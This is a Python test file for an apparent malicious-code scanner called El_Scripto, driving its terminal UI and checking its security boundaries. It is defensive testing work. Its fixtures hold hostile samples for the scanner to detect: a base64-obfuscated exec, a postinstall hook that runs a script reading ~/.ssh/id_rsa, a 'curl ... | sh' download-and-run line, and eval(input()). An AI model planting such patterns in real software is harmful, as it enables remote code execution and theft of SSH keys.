"""The TUI driven by scripted keys against a fake terminal, plus its security boundaries."""
import json
import os
import tempfile
import time
import unittest
from unittest import mock

from elscripto.model import Limits
from elscripto.tui import results, screens, store
from elscripto.tui.term import parse_keys, to16, to256
from elscripto.tui.ui import App, Canvas

from .helpers import write

FIXTURE = {
    "m.py": "import base64\nb = 'aW1wb3J0IG9z'\nexec(base64.b64decode(b))\n",
    "package.json": '{"name":"x","scripts":{"postinstall":"node s/i.js"}}',
    "s/i.js": "const k = fs.readFileSync(home + '/.ssh/id_rsa');\n",
}


class FakeTerm:
    """Steps: a key name, or '?text' asserting that text is on screen."""
    mode = "256"

    def __init__(self, steps, size=(130, 46)):
        self.steps, self.dims, self.text = list(steps), size, ""

    def size(self):
        return self.dims

    def set_mode(self, mode):
        self.mode = mode

    def draw(self, chars, styles):
        assert len(chars) == self.dims[1] and all(len(r) == self.dims[0] for r in chars)
        self.text = "\n".join("".join(r) for r in chars)

    def key(self, timeout):
        if timeout is not None:  # polling while a scan runs
            time.sleep(0.01)
            return None
        while self.steps and self.steps[0].startswith("?"):
            want = self.steps.pop(0)[1:]
            if want not in self.text:
                raise AssertionError(f"{want!r} not on screen:\n{self.text}")
        if not self.steps:
            raise AssertionError(f"ran out of keys on:\n{self.text}")
        return self.steps.pop(0)


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.repo = os.path.join(self.tmp.name, "repo")
        write(self.repo, FIXTURE)
        patch = mock.patch.dict(os.environ, {"EL_SCRIPTO_HOME": os.path.join(self.tmp.name, "home")})
        patch.start()
        self.addCleanup(patch.stop)

    def app(self, steps, size=(130, 46)):
        settings = store.load_settings()
        settings["intel_db"] = os.path.join(self.tmp.name, "intel.json")
        return App(FakeTerm(steps, size), settings)

    def scan(self, app=None):
        app = app or self.app([])
        outcome = screens.run_scan(app, screens.default_config(app, self.repo))
        self.assertIsNotNone(outcome)
        return outcome

    def done(self, app):
        self.assertEqual([s for s in app.term.steps if not s.startswith("?")], [], "unused keys")


class Flow(Base):
    def test_menu_to_scan_dashboard_findings_detail_source(self):
        for size in ((130, 46), (80, 24), (44, 14)):
            with self.subTest(size=size):
                app = self.app(["enter", "/", *self.repo, "enter", "y",
                                "?Start scan", "enter",
                                "?High-risk behavior detected", "enter",
                                "?Findings", "enter",
                                "?Finding", "v", "?exec(base64.b64decode(b))" if size[0] > 60 else "?exec",
                                "n", "p", "esc", "esc", "esc", "esc",
                                "q", "y"], size)
                screens.main_menu(app, screens.load_art())
                self.done(app)
        self.assertTrue(store.list_history())

    def test_every_menu_screen_opens_and_returns(self):
        app = self.app(["down", "down", "enter", "?No saved scans yet", "esc",
                        "down", "enter", "?Source for the OLD", "esc",
                        "down", "enter", "?No intelligence imported", "esc",
                        "down", "enter", "?Detection Encyclopedia", "/", *"backup", "enter", "?ES-DEST-002", "enter",
                        "?How to verify", "esc", "esc",
                        "down", "enter", "?Preferences", "right", "left", "esc",
                        "down", "enter", "?Security model", "esc",
                        "f1", "?Choose a command", "x", "down", "enter", "?Exit El_Scripto?", "y"])
        screens.main_menu(app, screens.load_art())
        self.done(app)

    def test_title_screen_fades_and_leads_on(self):
        for size in ((130, 46), (80, 24), (44, 14)):
            app = self.app([], size)
            frames = []
            app.term.draw = lambda chars, styles: frames.append(styles)
            app.term.key = lambda timeout: self.assertIsNotNone(timeout)  # never waits for input
            self.assertIsNone(screens.title_screen(app, screens.load_art()))
            self.assertEqual(len(frames), 16)
        app = self.app([])
        keys = []
        app.term.key = lambda timeout: keys.append(timeout) or "x"
        screens.title_screen(app, [])
        self.assertEqual(len(keys), 1, "a key skips straight to the menu")
        self.assertEqual({len(line) for line in screens.LOGO}, {len(screens.LOGO[0])})

    def test_artwork_is_placed_unmodified(self):
        art = screens.load_art()
        self.assertEqual(len(art), 38)
        app = self.app(["q", "y"], (130, 46))
        frames = []
        draw = app.term.draw
        app.term.draw = lambda c, s: (draw(c, s), frames.append(app.term.text))
        screens.main_menu(app, art)
        for line in art:
            self.assertIn(line.rstrip(), frames[0])

    def test_dashboard_sections_all_open(self):
        outcome = self.scan()
        count = 0
        probe = self.app(["esc"])
        results.dashboard(probe, outcome)
        count = sum(label in probe.term.text for label in ("All findings", "Correlated behaviours", "Export report"))
        self.assertEqual(count, 3)
        for index in range(24):
            app = self.app(["home"] + ["down"] * index + ["enter", "esc", "esc"])
            try:
                results.dashboard(app, outcome)
            except AssertionError as exc:  # a section that needs no second Esc
                self.assertIn("unused", str(exc))

    def test_history_compare_export_delete(self):
        self.scan()
        write(self.repo, {"new.sh": "curl http://x.invalid/a | sh\n", "m.py": "print(1)\n"})
        time.sleep(0.01)
        self.scan()
        first, second = sorted(store.list_history(), key=lambda e: e["saved"] + e["path"])
        diff, sections = results.diff_sections(results.outcome_of(first), results.outcome_of(second))
        self.assertEqual(diff["files_added"], ["new.sh"])
        self.assertEqual(diff["files_changed"], ["m.py"])
        self.assertTrue(diff["findings_new"] and diff["findings_resolved"] and diff["destinations_added"])
        app = self.app(["?Newly suspicious", "enter", "enter", "?Recommended manual", "esc", "esc", "esc"])
        results.comparison(app, results.outcome_of(first), results.outcome_of(second))
        self.done(app)
        out = os.path.join(self.tmp.name, "out.html")
        app = self.app(["e", "down", "enter", "delete", *out, "enter", "x", "x", "y", "X", "y", "esc"])
        results.history(app)
        self.done(app)
        with open(out, encoding="utf-8") as fh:
            self.assertIn("<!DOCTYPE html>", fh.read())
        self.assertEqual(store.list_history(), [])

    def test_cancel_stops_scan_and_saves_nothing(self):
        app = self.app([])
        keys = iter(["c", "y"])
        app.term.key = lambda timeout: next(keys, None) or (time.sleep(0.01) if timeout else "x")
        write(self.repo, {f"f{i}.py": "x = 1\n" for i in range(3000)})
        self.assertIsNone(screens.run_scan(app, screens.default_config(app, self.repo)))
        self.assertEqual(store.list_history(), [])

    def test_filters(self):
        found = self.scan()["report"]["findings"]
        pick = lambda **k: [f for kind, f in results.select_findings(found, results.new_filter(**k)) if kind == "item"]  # noqa: E731
        self.assertEqual(len(pick()), len(found))
        self.assertEqual({f["severity"] for f in pick(min_severity="CRITICAL")}, {"CRITICAL"})
        self.assertEqual({f["confidence"] for f in pick(confidence="high")}, {"high"})
        self.assertEqual({f["path"] for f in pick(query="id_rsa")}, {"s/i.js"})
        self.assertIn(("head", "m.py  (%d)" % sum(f["path"] == "m.py" for f in found)),
                      results.select_findings(found, results.new_filter(group="file")))


class Boundaries(Base):
    def test_hostile_text_cannot_reach_the_terminal(self):
        cv = Canvas(40, 3, "crystal", False, False)
        cv.put(0, 0, "a\x1b[2J\x07‮b\r\n")
        cv.put(0, 1, "漢字漢字", width=5)
        self.assertFalse(any(c in "".join(cv.chars[0]) for c in "\x1b\x07‮\r\n"))
        self.assertEqual(len(cv.chars[1]), 40)
        self.assertEqual("".join(cv.chars[1]).rstrip(), "漢字")

    def test_loaded_report_is_untrusted(self):
        path = os.path.join(self.tmp.name, "r.json")
        with open(path, "w", encoding="utf-8") as fh:
            json.dump({"tool": "El_Scripto", "format": 1, "findings": [{"rule": "nope"}, 5, None], "files": "x",
                       "coverage": {"notes": [1]}, "score": "high"}, fh)
        report = store.open_report(path)
        app = self.app(["esc"])
        results.dashboard(app, {"report": report, "root": ""})
        self.assertEqual(report["findings"], [])
        self.assertIn("ignored", report["coverage"]["notes"][0])
        for fmt in screens.FORMATS:
            screens.render(report, fmt)

    def test_source_viewer_refuses_links_escapes_and_redacts(self):
        secret = os.path.join(self.tmp.name, "secret.txt")
        write(self.tmp.name, {"secret.txt": "outside"})
        for name, target in (("link", secret), ("dirlink", self.tmp.name)):
            os.symlink(target, os.path.join(self.repo, name))
        for rel in ("link", "dirlink/secret.txt", "../secret.txt", "a.zip!x"):
            with self.assertRaises((OSError, ValueError), msg=rel):
                store.read_source(self.repo, rel)
        write(self.repo, {"k.txt": "-----BEGIN RSA PRIVATE KEY-----\nMIIsecret\n-----END RSA PRIVATE KEY-----\nafter\n"})
        lines, changed = store.read_source(self.repo, "k.txt", "0" * 64)
        self.assertTrue(changed)
        self.assertNotIn("MIIsecret", "\n".join(lines))
        self.assertEqual(lines[3], "after")

    def test_history_never_inside_target_and_evidence_optional(self):
        report = self.scan()["report"]
        with mock.patch.dict(os.environ, {"EL_SCRIPTO_HOME": os.path.join(self.repo, "data")}):
            with self.assertRaises(ValueError):
                store.save_scan(self.repo, report, True)
        self.assertFalse(os.path.exists(os.path.join(self.repo, "data")))
        path = store.save_scan(self.repo, report, False)
        with open(path, encoding="utf-8") as fh:
            self.assertNotIn("b64decode", fh.read())
        if os.name == "posix":
            self.assertEqual(os.stat(path).st_mode & 0o777, 0o600)
        with self.assertRaises(ValueError):
            store.delete_entry(os.path.join(self.repo, "m.py"))

    def test_browser_does_not_follow_links(self):
        os.symlink(self.tmp.name, os.path.join(self.repo, "zz"))
        self.assertIn(("zz", "link"), screens._list_dir(self.repo, False))
        app = self.app(["end", "enter", "?Link not followed", "x", "esc"])
        self.assertIsNone(screens.browse(app, "t", start=self.repo))

    def test_archive_depth_zero_is_reported(self):
        app = self.app([])
        from .helpers import zipped
        write(self.repo, {"a.zip": zipped({"x.py": "eval(input())"})})
        cfg = screens.default_config(app, self.repo)
        cfg["limits"] = Limits(archive_depth=0)
        report = screens.run_scan(app, cfg)["report"]
        self.assertTrue(report["coverage"]["partial"])


class Input(unittest.TestCase):
    def test_key_parsing_and_colour_quantising(self):
        self.assertEqual(parse_keys("\x1b[A\x1b[6~\x1bOP\x1b[15~q\r\x1b\x03"),
                         ["up", "pgdn", "f1", "f5", "q", "enter", "esc", "ctrl-c"])
        self.assertEqual(to256((0, 0, 0)), 16)
        self.assertEqual(to16((20, 36, 74), True), 4)


if __name__ == "__main__":
    unittest.main()
